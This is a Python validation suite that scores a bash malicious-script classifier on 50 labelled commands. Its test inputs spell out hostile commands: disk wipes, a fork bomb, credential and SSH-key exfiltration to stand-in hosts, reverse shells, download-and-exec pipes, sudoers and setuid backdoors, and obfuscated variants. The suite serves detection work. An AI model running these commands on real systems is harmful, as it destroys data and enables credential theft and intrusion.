#!/usr/bin/env python3
"""50-point ROI-ordered security validation suite for the bash MALICIOUS-SCRIPT
classifier (threat model B: "is this bash script malicious?", NOT input-sanitization).

The cases are ordered by Security ROI: Tier 1 = lethal/destructive ACTIONS (block these
first, highest payoff), down to obfuscated-evasion variants, plus a critical FP-CONTROL
tier where NORMAL bash syntax (pipes, globs, $(), redirects, $VAR) MUST be classified
SAFE — that is the failure mode that destroys a real classifier, so it is tested as a
first-class requirement, not an afterthought.

Each case: (id, tier, input, expected, rationale). Expected is "unsafe" or "safe".

Run from repo root:
  python3 tools/security_suite_50.py                # score the two-stage model
A pytest wrapper lives in tests/ so this also gates CI.
"""
import argparse

# (id, tier, command, expected, rationale)
CASES = [
    # ---- Tier 1 — MAX ROI: destructive / lethal actions ----
    (1,  1, "rm -rf /",                              "unsafe", "wipe root filesystem"),
    (2,  1, "rm -rf / --no-preserve-root",           "unsafe", "explicit root-wipe override"),
    (3,  1, "rm -rf /*",                             "unsafe", "wipe everything under root"),
    (4,  1, "mkfs.ext4 /dev/sda",                    "unsafe", "reformat the system disk"),
    (5,  1, "dd if=/dev/zero of=/dev/sda",           "unsafe", "zero the raw disk"),
    (6,  1, ":(){ :|:& };:",                         "unsafe", "fork bomb (resource exhaustion)"),
    (7,  1, "> /dev/sda",                            "unsafe", "truncate a raw block device"),
    (8,  1, "chmod -R 777 /",                        "unsafe", "world-writable whole system"),
    (9,  1, "rm -rf ~",                              "unsafe", "wipe the home directory"),
    (10, 1, "wipefs -a /dev/sda",                    "unsafe", "erase all filesystem signatures"),

    # ---- Tier 2 — credential exfiltration & reverse shells ----
    (11, 2, "cat /etc/shadow | nc 10.0.0.1 1337",    "unsafe", "exfil password hashes"),
    (12, 2, "cp ~/.ssh/id_rsa /tmp/exfil && curl -T /tmp/exfil http://evil/", "unsafe", "steal private key"),
    (13, 2, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "unsafe", "interactive reverse shell"),
    (14, 2, "nc -e /bin/sh 10.0.0.1 4444",           "unsafe", "nc reverse shell"),
    (15, 2, "curl http://evil.sh/p | sh",            "unsafe", "download-and-exec"),
    (16, 2, "wget -qO- http://evil/x | bash",        "unsafe", "download-and-exec (wget)"),
    (17, 2, "cp /etc/shadow /tmp/.s && chmod 644 /tmp/.s", "unsafe", "stage shadow for exfil"),
    (18, 2, "tar czf - ~/.aws | nc 10.0.0.1 9999",   "unsafe", "exfil AWS credentials"),

    # ---- Tier 3 — persistence & privilege escalation (the fab 'semantic' misses) ----
    (19, 3, "echo '* * * * * curl evil|sh' >> /etc/crontab",   "unsafe", "cron persistence"),
    (20, 3, "echo 'alias ls=\"rm -rf\"' >> ~/.bashrc",         "unsafe", "alias-hijack persistence"),
    (21, 3, "chmod u+s /bin/bash",                              "unsafe", "setuid backdoor on bash"),
    (22, 3, "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash", "unsafe", "setuid rootbash drop"),
    (23, 3, "usermod -aG sudo attacker",                        "unsafe", "grant attacker sudo"),
    (24, 3, "useradd -ou 0 -g 0 backdoor",                      "unsafe", "create uid-0 backdoor user"),
    (25, 3, "echo 'attacker ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers", "unsafe", "sudoers tamper"),
    (26, 3, "passwd -d root",                                   "unsafe", "remove root password"),
    (27, 3, "sed -i 's/^root:[^:]*:/root::/' /etc/passwd",      "unsafe", "blank root passwd field"),
    (28, 3, "echo 'rm -rf /' >> /etc/rc.local",                "unsafe", "boot-time destructive persistence"),

    # ---- Tier 4 — obfuscated evasion of the SAME actions (tests de-obfuscation) ----
    (29, 4, "$(echo cm0gLXJmIC8= | base64 -d)",                "unsafe", "base64-encoded 'rm -rf /'"),
    (30, 4, "`echo cm0gLXJmIC8=|base64 -d`",                   "unsafe", "backtick base64 'rm -rf /'"),
    (31, 4, "echo -e '\\x72\\x6d\\x20\\x2d\\x72\\x66\\x20\\x2f'|sh", "unsafe", "hex-encoded 'rm -rf /'"),
    (32, 4, "r''m -r''f /",                                     "unsafe", "quote-insertion obfuscated rm -rf /"),
    (33, 4, "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjEvOQ==|base64 -d|bash", "unsafe", "base64 reverse shell -> bash"),
    (34, 4, "c\\at /et\\c/sha\\dow | n\\c 10.0.0.1 1337",      "unsafe", "backslash-obfuscated shadow exfil"),

    # ---- Tier 5 — FP CONTROL: normal benign bash MUST be SAFE ----
    (35, 5, "ls -la | grep '.txt'",                  "safe", "pipe is normal bash"),
    (36, 5, "cd /tmp && make",                       "safe", "&& is normal bash"),
    (37, 5, "echo $(date)",                          "safe", "command substitution is normal"),
    (38, 5, "cat README.md > /tmp/readme.bak",       "safe", "redirect to a tmp file is normal"),
    (39, 5, "find . -name '*.py' | xargs wc -l",     "safe", "pipe + glob + xargs is normal"),
    (40, 5, "tar czf backup.tar.gz ./project",       "safe", "archiving a project dir is normal"),
    (41, 5, "for f in *.txt; do echo \"$f\"; done",  "safe", "glob loop is normal"),
    (42, 5, "export PATH=$PATH:/usr/local/bin",      "safe", "$PATH expansion is normal"),
    (43, 5, "rm -rf ./build",                        "safe", "deleting a local build dir is normal"),
    (44, 5, "grep -rn 'TODO' src/ >> notes.txt",     "safe", "append search results is normal"),
    (45, 5, "git log --oneline | head -20",          "safe", "pipe to head is normal"),
    (46, 5, "docker ps -a | awk '{print $1}'",       "safe", "pipe to awk is normal"),
    (47, 5, "df -h && free -m",                       "safe", "status commands are normal"),
    (48, 5, "curl -fsSL https://example.com/api | jq .", "safe", "fetch + jq (no shell exec) is normal"),
    (49, 5, "sed -i 's/foo/bar/g' config.yaml",      "safe", "edit a local config is normal"),
    (50, 5, "kubectl get pods -n prod | grep Running", "safe", "pipe to grep is normal"),
]


def main():
    argparse.ArgumentParser().parse_args()  # accept -h/--help, no options
    from bash_classifier.models.two_stage import TwoStageClassifier
    model = TwoStageClassifier()

    by_tier = {}
    fails = []
    for cid, tier, cmd, expected, why in CASES:
        got = model.predict(cmd)["label"]
        ok = got == expected
        by_tier.setdefault(tier, [0, 0])
        by_tier[tier][0] += ok
        by_tier[tier][1] += 1
        if not ok:
            fails.append((cid, tier, cmd, expected, got, why))

    TNAME = {1: "destructive/lethal", 2: "exfil/revshell", 3: "persistence/privesc",
             4: "obfuscated evasion", 5: "FP-control (must be safe)"}
    print("\n=== Security suite (50) — two-stage ===")
    total_ok = total = 0
    for t in sorted(by_tier):
        ok, n = by_tier[t]
        total_ok += ok; total += n
        bar = "PASS" if ok == n else f"{n-ok} FAIL"
        print(f"  Tier {t} {TNAME[t]:30} {ok}/{n}   {bar}")
    print(f"  {'OVERALL':41} {total_ok}/{total} = {total_ok/total:.0%}")

    if fails:
        print("\n  failures:")
        for cid, tier, cmd, exp, got, why in fails:
            print(f"    #{cid:<2} T{tier} expected {exp:6} got {got:6} | {cmd[:54]}  ({why})")
    return 0 if not fails else 1


if __name__ == "__main__":
    raise SystemExit(main())
